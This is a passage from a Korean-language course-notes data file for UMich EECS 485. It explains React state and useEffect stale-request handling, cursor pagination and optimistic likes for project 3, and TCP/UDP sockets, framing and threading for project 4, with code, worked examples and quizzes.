          'React 컴포넌트의 데이터 흐름은 단방향(One-way Data Flow, 부모 → 자식)입니다. Props는 부모 컴포넌트가 자식에게 내려주는 읽기 전용(Immutable) 입력값이며, 자식이 Props를 직접 수정해서는 안 됩니다. 반면 State(useState)는 컴포넌트 내부가 소유하는 가변 데이터로, 반드시 setter 함수(setLikes)를 통해 새 참조값으로 갱신해야 React가 리렌더링을 스케줄링합니다.',
          '배열이나 객체 State를 갱신할 때는 반드시 불변성(Immutability)을 지켜야 합니다. 예를 들어 comments.push(newComment); setComments(comments); 처럼 기존 배열을 직접 변경하면 배열의 메모리 참조(Object.is 비교)가 그대로여서 React가 변화를 감지하지 못하고 리렌더링을 생략합니다. 반드시 setComments((prev) => [...prev, newComment])처럼 새 배열을 만들어 넘겨야 하며, 리스트 렌더링 시 각 항목에는 배열 인덱스가 아닌 안정적인 고유 id(key={comment.commentid})를 지정해야 Diffing 오류가 나지 않습니다.',
        ],
        bullets: [
          'Props: 부모→자식 전달, 읽기 전용 / State: 컴포넌트 내부 소유, setState 호출 시 비동기 배칭(Batching) 리렌더링 트리거',
          '상태 끌어올리기(Lifting State Up): 형제 컴포넌트(예: PostHeader와 PostLikes)가 같은 데이터를 공유해야 하면 가장 가까운 공통 부모로 State를 올리고 콜백 함수를 Props로 내려줌',
          '함수형 업데이트: 이전 상태에 의존하는 갱신은 setCount(count + 1) 대신 setCount(prev => prev + 1)을 써야 클로저의 오래된(Stale) 스냅샷 문제를 방지',
          'List Key 규칙: 항목이 추가·삭제·정렬되는 목록에 key={index}를 쓰면 React가 잘못된 DOM 인스턴스 상태를 재사용하는 버그 발생 → 반드시 DB의 고유 ID 사용',
        ],
      },
      {
        heading: '3. useEffect 생명주기, 비동기 fetch와 Stale Request(Race Condition) 방어',
        body: [
          'React 컴포넌트 함수 본문은 순수하게 UI를 계산해 반환하는 렌더링 단계이므로, 네트워크 요청(fetch), 타이머 등록, 이벤트 리스너 같은 부수 효과(Side Effect)는 렌더링 직후 실행되는 useEffect 훅 안에 작성해야 합니다. useEffect의 두 번째 인자인 의존성 배열(Dependency Array)은 이 효과가 언제 재실행될지를 결정합니다: 빈 배열 []이면 마운트 시 딱 1회, [url]이면 마운트 시 + url이 바뀔 때마다, 배열을 아예 생략하면 매 렌더링마다 실행됩니다(이때 내부에서 setState를 부르면 무한 루프!).',
          'EECS 485 P3에서 가장 유명한 실전 버그이자 시험 단골 문제는 비동기 fetch의 경쟁 상태(Race Condition / Stale Request)입니다. 사용자가 url1을 요청한 직후 빠르게 url2로 전환했다고 가정합시다. 네트워크 지연은 비결정적이므로 나중에 보낸 url2 응답이 먼저 도착해 화면을 갱신한 뒤, 뒤늦게 도착한 url1 응답이 setState를 호출해 최신 화면을 옛날 데이터로 덮어써 버릴 수 있습니다.',
          '이를 막는 정석이 useEffect의 Cleanup 함수와 불리언 플래그(let ignoreStaleRequest = false)입니다. 컴포넌트가 언마운트되거나 의존성([url])이 바뀌어 새 effect가 실행되기 직전, React는 이전 effect가 반환한 cleanup 함수(() => { ignoreStaleRequest = true; })를 먼저 호출합니다. 따라서 이전 fetch의 .then() 콜백이 뒤늦게 실행되더라도 클로저에 캡처된 ignoreStaleRequest가 이미 true이므로 setState를 건너뛰게 됩니다. 최신 브라우저에서는 AbortController로 실제 HTTP 요청 자체를 취소하는 방식도 널리 쓰입니다.',
        ],
        bullets: [
          '의존성 배열 3패턴: [] (마운트 1회) / [a, b] (a 또는 b 변경 시 재실행) / 생략 (매 렌더링마다 실행 → 무한 fetch 주의)',
          'Cleanup 실행 시점: ① 컴포넌트 언마운트 시 ② 의존성 변경으로 다음 effect를 실행하기 직전 (이전 effect 정리)',
          'fetch() 주의점: fetch는 HTTP 404/500 에러에서도 Promise를 reject하지 않고 resolve함! 반드시 if (!response.ok) throw Error(response.statusText) 체크 필수',
          '인증 쿠키 전송: 동일 출처 API 호출 시 fetch(url, { credentials: "same-origin" }) 옵션을 명시해 Flask 세션 쿠키가 빠지지 않도록 보장',
        ],
      },
      {
        heading: '4. REST JSON API 페이지네이션과 낙관적 UI(Optimistic UI) 패턴',
        body: [
          'EECS 485 P3의 무한 스크롤 피드는 백엔드 REST API가 GET /api/v1/posts/?size=10&page=0&postid_lte=42 형태로 페이지네이션(Pagination)을 지원하는 구조입니다. 여기서 postid_lte 파라미터가 왜 필요한지 이해하는 것이 핵심입니다. 만약 단순히 OFFSET(page * size)만 쓴다면, 사용자가 1페이지를 보는 동안 누군가 새 글을 1개 올렸을 때 2페이지를 요청하면 1페이지의 마지막 글이 2페이지 맨 앞에 중복으로 나타나는(Duplicate Row) 버그가 생깁니다. 첫 페이지 조회 시점의 최대 postid를 고정(postid_lte)해 커서처럼 사용하면 새 글이 추가되어도 기존 스크롤 목록이 밀리지 않습니다.',
          '또한 좋아요 토글(POST /api/v1/likes/?postid=3, DELETE /api/v1/likes/17/)처럼 사용자가 즉각적인 피드백을 기대하는 상호작용에서는 응답이 돌아온 뒤 UI를 바꾸는 비관적 업데이트 대신, 서버 요청을 보냄과 동시에 화면의 하트 아이콘과 숫자를 먼저 바꿔주는 낙관적 UI(Optimistic UI) 패턴을 쓸 수 있습니다. 단, 서버 요청이 실패(네트워크 오류, 403 등)했을 때 이전 상태로 깔끔하게 롤백(Rollback)하고, 응답으로 돌아온 실제 리소스 URL(/api/v1/likes/17/)을 저장해 두어야 다음 취소(DELETE) 요청이 정상 동작합니다.',
        ],
        bullets: [
          'EECS 485 P3 API 설계: GET /api/v1/posts/ 는 { "next": "/api/v1/posts/?size=10&page=1&postid_lte=42", "results": [...], "url": "..." } 형태 반환',
          'postid_lte의 역할: 피드 탐색 중 신규 게시글이 삽입되어도 페이지 경계가 밀려 중복 게시글이 노출되는 현상을 방지',
          '낙관적 업데이트(Optimistic UI): 클릭 즉시 상태 반영 → 백그라운드 fetch → 실패 시 이전 스냅샷으로 복구(Rollback)',
          '더블클릭/중복 요청 방지: 요청 진행 중(isSubmitting) 플래그로 중복 POST /api/v1/likes/ (409 Conflict 유발) 차단',
        ],
      },
    ],
    comparisonTable: {
      title: '웹 렌더링 아키텍처 비교: SSG (P1) vs SSR (P2) vs CSR / React SPA (P3)',
      headers: ['비교 항목', 'SSG (정적 사이트, P1)', 'SSR (서버 렌더링, P2 Flask)', 'CSR (React SPA, P3)'],
      rows: [
        [
          'HTML 생성 시점·장소',
          '빌드 타임 / 개발·CI 서버',
          '요청 타임 / 백엔드 서버 (Flask+Jinja2)',
          '런타임 / 클라이언트 브라우저 (React JS)',
        ],
        [
          '초기 로딩 (FCP) & 인터랙션 (TTI)',
          '가장 빠름 (정적 파일 즉시 전송)',
          'FCP 빠름, 매 액션마다 전체 페이지 재로드',
          '초기 JS 번들 다운로드로 FCP/TTI 지연, 이후 전환은 초고속',
        ],
        [
          '서버 요청 데이터 형식',
          '완성된 HTML/CSS/이미지 파일',
          '매 요청마다 완성된 HTML 문서 전체',
          '초기 1회 빈 HTML+JS 번들, 이후 순수 JSON REST API',
        ],
        [
          '동적 개인화 & 실시간 UI',
          '불가 (빌드 재실행 필요)',
          '가능하나 페이지 깜빡임 동반',
          '최적 (무한 스크롤, 즉시 좋아요/댓글, 낙관적 UI)',
        ],
        [
          'SEO (검색엔진 최적화)',
          '매우 우수 (완성 HTML)',
          '매우 우수 (완성 HTML)',
          '상대적으로 불리 (JS 실행 필요, 별도 SSR/프리렌더링 보완)',
        ],
      ],
    },
    workedExamples: [
      {
        title: '예제 1: 좋아요 클릭 시 P2(Flask SSR) vs P3(React CSR) 네트워크 흐름 비교',
        problem:
          '사용자가 게시글 3번의 "좋아요" 버튼을 눌렀을 때, EECS 485 P2(SSR)와 P3(CSR)에서 브라우저와 서버 사이에 오가는 HTTP 요청·응답 시퀀스와 DOM 갱신 범위를 단계별로 비교 추적하라.',
        steps: [
          '1단계 (P2 SSR — 요청): 브라우저가 HTML <form method="POST" action="/likes/?target=/"> 를 제출한다. 페이지 전체 이동이 시작되며 스크롤 위치가 초기화될 준비를 한다.',
          '2단계 (P2 SSR — 서버 처리 및 리다이렉트): Flask가 SQLite likes 테이블에 (logname, 3)을 INSERT하고, PRG 패턴에 따라 HTTP 302 Found (Location: /) 응답을 보낸다.',
          '3단계 (P2 SSR — 재조회 및 전체 재렌더링): 브라우저가 자동으로 GET / 를 다시 요청한다. Flask는 모든 게시글·댓글·좋아요를 DB에서 다시 조회해 수십 KB짜리 전체 HTML을 렌더링해 내려주고, 브라우저는 DOM 트리 전체를 파기하고 처음부터 다시 그린다.',
          '4단계 (P3 CSR — 비동기 API 요청): React의 onClick 핸들러가 event.preventDefault() 후 fetch("/api/v1/likes/?postid=3", { method: "POST", credentials: "same-origin" }) 만 백그라운드로 전송한다. 페이지 이동은 전혀 일어나지 않는다.',
          '5단계 (P3 CSR — JSON 응답 및 최소 DOM 패치): 서버가 HTTP 201 Created 와 작은 JSON { "likeid": 17, "url": "/api/v1/likes/17/" } 만 반환한다. React는 해당 Post 컴포넌트의 State만 갱신하고 Virtual DOM Diffing을 통해 하트 버튼과 좋아요 숫자 <span> 딱 2개 노드만 실제 DOM에서 수정한다.',
        ],
        answer:
          'P2(SSR)는 2번의 HTTP 왕복(POST→302→GET)과 전체 HTML·DOM 재생성이 발생하지만, P3(CSR)는 1번의 경량 JSON API 요청과 변경된 컴포넌트의 최소 DOM 패치만으로 동작해 네트워크 대역폭과 사용자 체감 반응성을 극적으로 개선한다.',
      },
      {
        title: '예제 2: React useEffect Race Condition 발생과 ignoreStaleRequest Cleanup 추적',
        problem:
          'PostDetail 컴포넌트가 props.url을 의존성으로 갖는 useEffect에서 fetch(url)을 호출한다. t=0ms에 사용자가 url="/api/v1/posts/1/"을 열었고(응답 지연 800ms), t=50ms에 바로 url="/api/v1/posts/2/"로 전환했다(응답 지연 100ms). Cleanup이 없을 때의 버그와 ignoreStaleRequest Cleanup이 있을 때의 실행 순서를 시간순으로 추적하라.',
        steps: [
          '1단계 (t=0ms, Effect #1 시작): url="/api/v1/posts/1/"로 렌더링 후 Effect #1 실행. 클로저 #1 안에 ignore1 = false 생성, fetch(post1) 전송(완료 예정 t=800ms).',
          '2단계 (t=50ms, url 변경 및 Cleanup 실행): 사용자가 post2로 이동. React는 Effect #2를 실행하기 직전에 Effect #1이 반환한 cleanup 함수를 호출하여 클로저 #1의 ignore1 = true 로 바꾼다.',
          '3단계 (t=50ms, Effect #2 시작): 새 클로저 #2 안에 독립된 지역 변수 ignore2 = false 생성, fetch(post2) 전송(완료 예정 t=150ms).',
          '4단계 (t=150ms, post2 응답 도착): fetch(post2)의 .then() 실행. ignore2가 false이므로 정상적으로 setPost(data2) 호출 → 화면에 post2 표시.',
          '5단계 (t=800ms, 지연된 post1 응답 도착): Cleanup이 없었다면 여기서 setPost(data1)이 실행되어 현재 URL은 post2인데 화면엔 post1이 뜨는 치명적 불일치 버그가 발생한다. 그러나 Cleanup이 있으므로 콜백이 if (!ignore1) 을 검사할 때 ignore1 === true 임을 확인하고 오래된 응답을 안전하게 폐기한다.',
        ],
        answer:
          '각 effect 호출이 자신만의 클로저 변수 ignoreStaleRequest를 보유하고 의존성 변경 직전 cleanup이 이전 클로저의 플래그만 true로 전환하기 때문에, 네트워크 응답이 역순으로 도착해도 최신 요청의 결과만 화면에 반영된다.',
      },
    ],
    codeExample: {
      title: 'EECS 485 P3 패턴: useEffect Stale Request 방어 + 낙관적 좋아요 토글 (React/TypeScript)',
      language: 'tsx',
      code: `import { useEffect, useState } from "react";

interface PostData {
  postid: number;
  owner: string;
  imgUrl: string;
  likes: { lognameLikesThis: boolean; numLikes: number; url: string | null };
}

export function PostCard({ url }: { url: string }) {
  const [post, setPost] = useState<PostData | null>(null);
  const [isLiking, setIsLiking] = useState(false);

  useEffect(() => {
    let ignoreStaleRequest = false;
    fetch(url, { credentials: "same-origin" })
      .then((res) => {
        if (!res.ok) throw new Error(res.statusText);
        return res.json();
      })
      .then((data: PostData) => {
        if (!ignoreStaleRequest) setPost(data);
      })
      .catch((err) => console.error("Failed to fetch post:", err));
    return () => {
      ignoreStaleRequest = true;
    };
  }, [url]);

  async function handleToggleLike() {
    if (!post || isLiking) return;
    const prevLikes = post.likes;
    const nextLiked = !prevLikes.lognameLikesThis;
    setIsLiking(true);
    // 낙관적 UI: 서버 응답 전에 즉시 화면 갱신
    setPost((cur) =>
      cur ? { ...cur, likes: { ...cur.likes, lognameLikesThis: nextLiked, numLikes: cur.likes.numLikes + (nextLiked ? 1 : -1) } } : cur
    );
    try {
      const res = nextLiked
        ? await fetch(\`/api/v1/likes/?postid=\${post.postid}\`, { method: "POST", credentials: "same-origin" })
        : await fetch(prevLikes.url!, { method: "DELETE", credentials: "same-origin" });
      if (!res.ok) throw new Error(res.statusText);
      const createdUrl = nextLiked ? (await res.json()).url : null;
      setPost((cur) => (cur ? { ...cur, likes: { ...cur.likes, url: createdUrl } } : cur));
    } catch {
      // 실패 시 이전 상태로 안전하게 롤백
      setPost((cur) => (cur ? { ...cur, likes: prevLikes } : cur));
    } finally {
      setIsLiking(false);
    }
  }

  if (!post) return <p>Loading...</p>;
  return <button onClick={handleToggleLike}>{post.likes.lognameLikesThis ? "Unlike" : "Like"} ({post.likes.numLikes})</button>;
}`,
      walkthrough: [
        'useEffect 내부에 지역 변수 let ignoreStaleRequest = false를 두고 cleanup 함수에서 true로 전환해, url prop이 빠르게 바뀔 때 발생하는 Race Condition을 원천 차단합니다.',
        'fetch()는 404/500 응답에서도 예외를 던지지 않으므로 if (!res.ok) throw new Error(...) 검사를 반드시 거쳐야 잘못된 에러 JSON이 post state에 들어가는 것을 막습니다.',
        'handleToggleLike()는 isLiking 가드로 연타 시 중복 POST(409 Conflict)를 막고, 응답이 오기 전 UI를 먼저 바꾸는 낙관적 업데이트(Optimistic UI)를 수행합니다.',
        'setPost(cur => ...) 함수형 업데이터와 객체 스프레드({ ...cur, likes: { ... } })로 불변성을 지켜 React가 변경을 정확히 감지하게 합니다.',
        'POST 성공 시 서버가 반환한 새 like의 URL(createdUrl)을 저장해 두어야 이후 좋아요 취소(DELETE)가 동작하며, 에러 시 catch 블록에서 prevLikes 스냅샷으로 롤백합니다.',
      ],
    },
    pitfalls: [
      'React State 배열/객체를 직접 변이(posts.push(x); setPosts(posts))하는 실수: 참조 주소가 같아 React가 변경을 무시하고 화면을 다시 그리지 않습니다. 반드시 새 배열 [...posts, x]를 생성하세요.',
      'useEffect에서 의존성 배열을 생략하거나, 매 렌더마다 새로 생성되는 객체/배열을 의존성 배열에 넣는 실수: setState → 리렌더 → 새 참조 생성 → useEffect 재실행 → 무한 API 폭탄(Infinite Fetch Loop)이 발생합니다.',
      'EECS 485 P3에서 fetch 후 response.ok를 검사하지 않거나, credentials: "same-origin"을 누락하는 실수: 인증 쿠키가 안 실려 403 에러 JSON이 오는데 이를 정상 데이터로 착각해 컴포넌트가 크래시합니다.',
      'SSG/SSR/CSR 선택 시 무조건 SPA가 우월하다고 생각하는 실수: 정적 문서·블로그는 SSG가 압도적으로 빠르고 저렴하며, 초기 SEO와 저사양 기기 로딩은 SSR이 유리합니다.',
    ],
    practiceTask:
      'EECS 485 P3의 무한 스크롤 피드 컴포넌트에서 "새 댓글 작성 폼(CommentForm)"을 구현하려고 합니다. 댓글 리스트 상태(comments)는 부모 Post 컴포넌트에 있고, 입력 폼은 자식 CommentForm 컴포넌트에 있습니다. (1) 사용자가 Enter를 눌렀을 때 페이지가 새로고침되지 않도록 막고, (2) POST /api/v1/comments/?postid=... 를 호출한 뒤, (3) 부모의 comments 상태를 불변성을 지켜 갱신하는 데이터 흐름과 핵심 코드를 설계하세요.',
    practiceHint:
      '자식에서 form의 onSubmit 핸들러에 e.preventDefault()를 호출하고, 부모가 내려준 onAddComment(newComment) 콜백 Props를 통해 부모 State를 setComments(prev => [...prev, newComment])로 업데이트하세요.',
    practiceSolution:
      '1) 부모 Post는 const [comments, setComments] = useState([]); 와 handleCommentAdded = (newComment) => setComments(prev => [...prev, newComment]); 를 정의해 <CommentForm postid={post.postid} onCommentAdded={handleCommentAdded} /> 로 내려준다. 2) 자식 CommentForm은 controlled input(const [text, setText] = useState(""))을 관리하며 onSubmit에서 e.preventDefault() 호출 후 fetch(`/api/v1/comments/?postid=${postid}`, { method: "POST", headers: { "Content-Type": "application/json" }, credentials: "same-origin", body: JSON.stringify({ text }) }) 실행. 3) res.ok 확인 후 반환된 댓글 JSON(commentid 포함)을 props.onCommentAdded(created)로 전달하고 setText("")로 입력창을 비운다.',
    quizzes: [
      {
        question: 'React의 useEffect(() => { fetch(url)... }, [url])에서 cleanup 함수가 실행되는 정확한 시점은?',
        options: [
          '컴포넌트가 최초로 마운트되기 직전',
          'fetch()가 시작되기 직전 매번',
          '컴포넌트가 언마운트될 때, 그리고 url이 변경되어 다음 effect가 실행되기 직전',
          'setState가 호출될 때마다 무조건',
        ],
        answerIndex: 2,
        explanation:
          'React는 컴포넌트가 언마운트될 때뿐만 아니라, 의존성 배열([url])의 값이 바뀌어 새로운 effect를 실행하기 직전에도 이전 effect의 cleanup 함수를 실행해 이전 구독이나 stale 요청을 정리합니다.',
      },
      {
        question: 'EECS 485 P3의 무한 스크롤 API(GET /api/v1/posts/?size=10&page=1&postid_lte=42)에서 postid_lte 파라미터가 존재하는 주된 이유는?',
        options: [
          'SQL Injection을 방어하기 위해',
          '사용자가 스크롤하는 동안 새 게시글이 추가되어도 다음 페이지에 이전 페이지 게시글이 중복 노출되는 것을 막기 위해',
          '브라우저가 쿠키를 자동으로 전송하게 만들기 위해',
          '이미지를 Base64로 압축하기 위해',
        ],
        answerIndex: 1,
        explanation:
          '단순 OFFSET 기반 페이지네이션은 조회 도중 최신 글이 삽입되면 전체 행이 뒤로 밀려 다음 페이지에 이미 본 글이 중복 등장합니다. 첫 페이지의 최대 postid를 postid_lte로 고정하면 스냅샷처럼 일관된 페이지네이션이 가능합니다.',
      },
      {
        question: '다음 중 React에서 배열 상태 items에 새 원소 newItem을 추가할 때 리렌더링이 정상적으로 보장되는 코드는?',
        options: [
          'items.push(newItem); setItems(items);',
          'items[items.length] = newItem; setItems(items);',
          'setItems((prev) => [...prev, newItem]);',
          'props.items.push(newItem);',
        ],
        answerIndex: 2,
        explanation:
          'React는 Object.is로 이전 상태와 새 상태의 참조를 비교합니다. push나 인덱스 대입은 기존 배열 참조를 그대로 유지하므로 리렌더링이 일어나지 않습니다. 스프레드 연산자로 새 배열을 반환하는 함수형 업데이트가 정석입니다.',
      },
      {
        question: '다음 중 SSR(Server-Side Rendering, 예: P2 Flask) 대비 CSR(Client-Side Rendering, 예: P3 React SPA)의 일반적인 특징으로 옳은 것은?',
        options: [
          '초기 페이지 진입 시 서버가 완성된 HTML 본문을 내려주므로 검색엔진 크롤링에 항상 더 유리하다',
          '사용자가 좋아요를 클릭할 때마다 브라우저가 전체 HTML 문서를 다시 받아와야 한다',
          '초기 JS 번들 로딩 비용이 있을 수 있으나, 이후 상호작용은 JSON API 통신과 부분 DOM 업데이트로 부드럽게 처리된다',
          '백엔드에 데이터베이스가 필요 없다',
        ],
        answerIndex: 2,
        explanation:
          'CSR은 초기에 빈 HTML과 JS 번들을 받아야 해 첫 로딩이 다소 무거울 수 있지만, 로드된 이후에는 필요한 JSON 데이터만 주고받으며 바뀐 부분만 DOM을 갱신하므로 UX가 매끄럽습니다.',
      },
    ],
    resources: [
      {
        label: 'React 공식 문서 — Learn React (State, Effect, Escape Hatches)',
        url: 'https://react.dev/learn',
        type: 'doc',
      },
      {
        label: 'UMich EECS 485 공식 코스 웹사이트 (P1~P3 스펙)',
        url: 'https://eecs485.org/',
        type: 'doc',
      },
      {
        label: 'MDN Web Docs — Fetch API 사용하기 (한국어)',
        url: 'https://developer.mozilla.org/ko/docs/Web/API/Fetch_API/Using_Fetch',
        type: 'doc',
      },
    ],
  },

  'um-485-3': {
    summary:
      '웹 브라우저와 서버, 그리고 분산 시스템의 노드들은 모두 운영체제가 제공하는 소켓(Socket) 추상화를 통해 TCP 또는 UDP 패킷을 주고받습니다. UMich EECS 485 P4(분산 MapReduce 프레임워크)에서는 매니저(Manager)와 워커(Worker) 간 작업 할당·종료 신호는 신뢰성이 보장되는 TCP로, 2초마다 생사 여부를 알리는 하트비트(Heartbeat)는 가볍고 비연결형인 UDP로 구현하며, 동시에 여러 소켓과 감시 루프를 처리하기 위해 파이썬 멀티스레딩(threading)을 활용합니다. TCP의 바이트 스트림 경계 문제, 스레드 동기화, 그리고 소켓 타임아웃을 활용한 우아한 종료(Graceful Shutdown)는 P4에서 가장 많은 데드락과 버그가 발생하는 핵심 영역입니다.',
    sections: [
      {
        heading: '1. 계층 모델과 TCP vs UDP: 신뢰성 연결과 경량 데이터그램',
        body: [
          '인터넷 프로토콜 스택(TCP/IP 4계층)에서 IP(네트워크 계층)는 목적지 호스트까지 패킷을 "최선형(Best-Effort)"으로 전달할 뿐, 패킷 유실·순서 뒤바뀜·중복을 보장하지 않습니다. 전송 계층(Transport Layer)의 TCP와 UDP는 포트 번호(Port, 0~65535)를 통해 한 머신 안의 특정 프로세스(소켓)로 데이터를 라우팅하면서 서로 다른 전달 보장을 제공합니다.',
          'TCP(Transmission Control Protocol)는 연결 지향형(Connection-Oriented) 바이트 스트림 프로토콜입니다. 통신 전 3-Way Handshake(SYN → SYN-ACK → ACK)로 양단의 시퀀스 번호를 동기화하고, 데이터 전송 중에는 누적 ACK, 타임아웃 재전송, 슬라이딩 윈도우 기반 흐름 제어(Flow Control: 수신자 버퍼 보호), 그리고 네트워크 과부하를 막는 혼잡 제어(Congestion Control)를 수행합니다. 덕분에 데이터는 유실 없이 보낸 순서 그대로 도착합니다.',
          'UDP(User Datagram Protocol)는 핸드셰이크도, 재전송도, 순서 보장도 없는 비연결형 메시지(Datagram) 프로토콜입니다. 헤더가 8바이트로 극도로 가볍고 지연 시간이 낮아, 패킷 하나가 유실되더라도 다음 패킷이 곧바로 오면 상관없는 실시간 스트리밍, 온라인 게임, DNS, 그리고 EECS 485 P4의 워커 하트비트(Heartbeat)에 이상적입니다. P4에서 워커가 2초마다 UDP 하트비트를 보내고 매니저가 10초 동안 소식이 없으면 장애로 간주하므로, UDP 패킷 1~2개가 유실되어도 다음 하트비트가 정상 복구해 줍니다.',
        ],
        bullets: [
          '소켓 4-튜플: TCP 연결은 (Source IP, Source Port, Dest IP, Dest Port)로 유일하게 식별되므로 하나의 서버 포트(예: 6000)가 수천 개의 클라이언트 연결을 동시에 구분 가능',
          'TCP 3-Way Handshake: Client(SYN, seq=x) → Server(SYN-ACK, seq=y, ack=x+1) → Client(ACK, ack=y+1) 후 데이터 전송 시작',
          'TCP는 "메시지 경계가 없는 바이트 스트림": send() 2번이 recv() 1번에 합쳐지거나 send() 1번이 recv() 3번으로 쪼개져 도착할 수 있음',
          'UDP는 "메시지 경계가 보존되는 데이터그램": sendto() 1번은 recvfrom() 1번에 통째로 도착하거나 아예 유실됨(단, MTU 초과 시 단편화 위험)',
        ],
      },
      {
        heading: '2. 소켓 API 생명주기와 TCP 메시지 프레이밍(Framing)',
        body: [
          'TCP 서버 소켓의 표준 흐름은 socket() 생성 → setsockopt(SO_REUSEADDR, 1) 설정 → bind((host, port))로 주소 바인딩 → listen()으로 연결 대기 큐 활성화 → accept()로 클라이언트 연결 수락(새로운 통신 전용 소켓 conn 반환) → recv()/sendall()로 데이터 송수신 → close()입니다. 여기서 SO_REUSEADDR 옵션은 직전에 종료된 서버가 TIME_WAIT 상태에 남아 있더라도 포트를 즉시 재사용하게 해 주므로 EECS 485 P4 테스트 재실행 시 "Address already in use" 에러를 막는 필수 설정입니다.',
          '초보자가 소켓 프로그래밍에서 가장 자주 범하는 치명적 오류는 "TCP에서 send(json_bytes)를 한 번 호출하면 상대방의 recv(4096) 한 번에 정확히 JSON 전체가 올 것"이라고 가정하는 것입니다. TCP는 순수 바이트 파이프이므로 큰 JSON 메시지가 두 번의 recv()로 잘려 오거나, 연속된 두 JSON 메시지가 한 번의 recv()에 붙어 올 수 있습니다.',
          '따라서 TCP 위에서는 반드시 애플리케이션 계층의 프레이밍(Framing) 규칙을 정해야 합니다. 실무와 EECS 485 P4에서 쓰는 대표적인 3가지 프레이밍은 ① 한 연결당 메시지 1개만 보내고 송신측이 shutdown(SHUT_WR) 또는 close()로 EOF(recv() == b"")를 알려 수신측이 루프로 끝까지 읽는 방식(EECS 485 P4의 기본 패턴!), ② 개행 문자(\\n)를 구분자로 쓰는 NDJSON(socket.makefile()의 readline 활용), ③ 메시지 앞에 4바이트 고정 길이 헤더(struct.pack("!I", len))를 붙이는 길이 접두사 방식입니다.',
        ],
        bullets: [
          'send() vs sendall(): send()는 커널 버퍼가 차면 일부 바이트만 보내고 반환할 수 있으므로 파이썬에서는 반드시 sendall() 사용',
          'recv(4096) 반환값 b"": 상대방이 연결을 정상 종료(FIN, EOF)했다는 신호 — while 루프의 종료 조건으로 필수 체크',
          'settimeout(1.0): accept()나 recv()가 영원히 블로킹되는 것을 막아 주기적으로 shutdown 플래그를 확인하게 함 (socket.timeout 예외를 무시하고 루프 재진입)',
          'UDP 소켓 흐름: connect/listen/accept 없이 bind() 후 recvfrom(4096)과 sendto(data, addr)만 바로 사용',
        ],
      },
      {
        heading: '3. 동시성 모델: 멀티스레딩, 파이썬 GIL과 공유 상태 동기화',
        body: [
          '단일 스레드 서버가 accept()나 recv() 같은 블로킹 I/O에 갇혀 있으면, 매니저가 새 작업을 받으면서 동시에 워커들의 UDP 하트비트를 수신하고 타임아웃된 워커를 검사하는 일을 병행할 수 없습니다. EECS 485 P4 매니저는 최소 3개의 역할이 동시에 돌아가야 합니다: ① TCP 리스너 스레드(작업 제출, 워커 등록/완료, shutdown 수신), ② UDP 하트비트 수신 스레드, ③ 장애 감시(Fault Tolerance) 스레드(또는 메인 스레드의 작업 스케줄링 루프).',
          '파이썬(CPython)에는 한 시점에 하나의 스레드만 파이썬 바이트코드를 실행할 수 있게 제한하는 GIL(Global Interpreter Lock)이 존재합니다. 따라서 순수 CPU 연산(행렬 곱셈 등)은 파이썬 스레드로 병렬화해도 빨라지지 않고 multiprocessing을 써야 합니다. 하지만 소켓 I/O, 파일 읽기, time.sleep() 대기 중에는 CPython이 GIL을 해제(Release)하므로, 네트워크 서버처럼 I/O-bound 작업에서는 threading이 매우 효율적으로 동시성을 제공합니다.',
          '여러 스레드가 공유 자료구조(예: workers 딕셔너리, job_queue, signals["shutdown"])에 동시에 접근할 때는 Race Condition을 조심해야 합니다. 두 스레드가 동시에 같은 워커 상태를 읽고 수정하거나, 딕셔너리를 순회하는 도중 다른 스레드가 키를 삭제하면 RuntimeError나 상태 손상이 발생합니다. 공유 상태 변경 구간은 threading.Lock(with lock:)으로 보호하거나, 스레드 안전한 queue.Queue를 사용해 스레드 간 메시지를 전달하는 것이 정석입니다. 또한 데드락(Deadlock)을 막기 위해 여러 Lock을 중첩 획득하지 말고 락 보유 중에는 블로킹 네트워크 I/O를 피해야 합니다.',
        ],
        bullets: [
          'I/O-bound (소켓·디스크 대기) → threading 유리 (대기 중 GIL 해제) / CPU-bound (Map/Reduce 실행기) → subprocess / multiprocessing 사용',
          'Thread-safe 통신: 공유 리스트 직접 수정 대신 queue.Queue(put/get) 또는 threading.Lock 사용',
          'Graceful Shutdown 패턴: 공유 딕셔너리 signals = {"shutdown": False} 를 두고, 모든 스레드의 while not signals["shutdown"]: 루프가 settimeout(1) 덕분에 최대 1초 안에 빠져나온 뒤 메인 스레드가 t.join()으로 깔끔하게 회수',
          'Busy Waiting 금지: while not ready: pass 는 CPU를 100% 태워 EECS 485 오토그레이더 타임아웃의 주범! 반드시 time.sleep(0.1), socket.settimeout(1), 또는 threading.Event/Condition.wait() 사용',
        ],
      },
      {
        heading: '4. TCP 연결 종료(4-Way Handshake)와 실전 네트워크 예외 처리',
        body: [
          'TCP 연결을 닫을 때는 양방향 스트림을 독립적으로 닫기 위해 4-Way Handshake(FIN → ACK, FIN → ACK)를 거칩니다. 먼저 close()를 호출한 쪽은 마지막 ACK를 보낸 뒤 곧바로 포트를 반납하지 않고 2*MSL(보통 30~60초) 동안 TIME_WAIT 상태에 머뭅니다. 이는 네트워크에 뒤늦게 떠돌던 이전 연결의 패킷이 새 연결에 섞이는 것을 막고, 마지막 ACK가 유실되어 상대방이 FIN을 재전송할 때 응답하기 위함입니다.',
          '분산 시스템에서는 상대 프로세스가 언제든 강제 종료(SIGKILL)될 수 있으므로 ConnectionRefusedError(상대 포트 미오픈), ConnectionResetError(상대 비정상 종료로 RST 수신), BrokenPipeError(닫힌 소켓에 쓰기 시도)를 반드시 try/except로 처리해야 합니다. 예를 들어 P4 매니저가 죽은 워커에게 작업을 TCP로 보내려 할 때 ConnectionRefusedError가 나면 서버 전체가 죽는 대신 해당 워커를 dead 상태로 마킹하고 작업을 다른 가용 워커에게 재할당해야 합니다.',
        ],
        bullets: [
          'TIME_WAIT의 역할: 지연 패킷 오수신 방지 + 마지막 ACK 유실 시 FIN 재전송 대응 → 서버 재시작 편의는 SO_REUSEADDR로 해결',
          'ConnectionRefusedError: 워커가 아직 bind 전이거나 이미 크래시해 포트가 닫혀 있을 때 발생 → P4에서는 워커 장애 감지의 즉각적 단서로 활용 가능',
          'with socket.socket(...) as sock: 컨텍스트 매니저를 습관화해 예외가 발생해도 파일 디스크립터(FD) 누수 방지',
        ],
      },
    ],
    comparisonTable: {
      title: '전송 계층 프로토콜 비교: TCP vs UDP (EECS 485 P4 관점)',
      headers: ['비교 기준', 'TCP (SOCK_STREAM)', 'UDP (SOCK_DGRAM)'],
      rows: [
        [
          '연결 방식',
          '연결 지향 (3-Way Handshake 필요)',
          '비연결형 (즉시 sendto / recvfrom)',
        ],
        [
          '신뢰성 & 순서 보장',
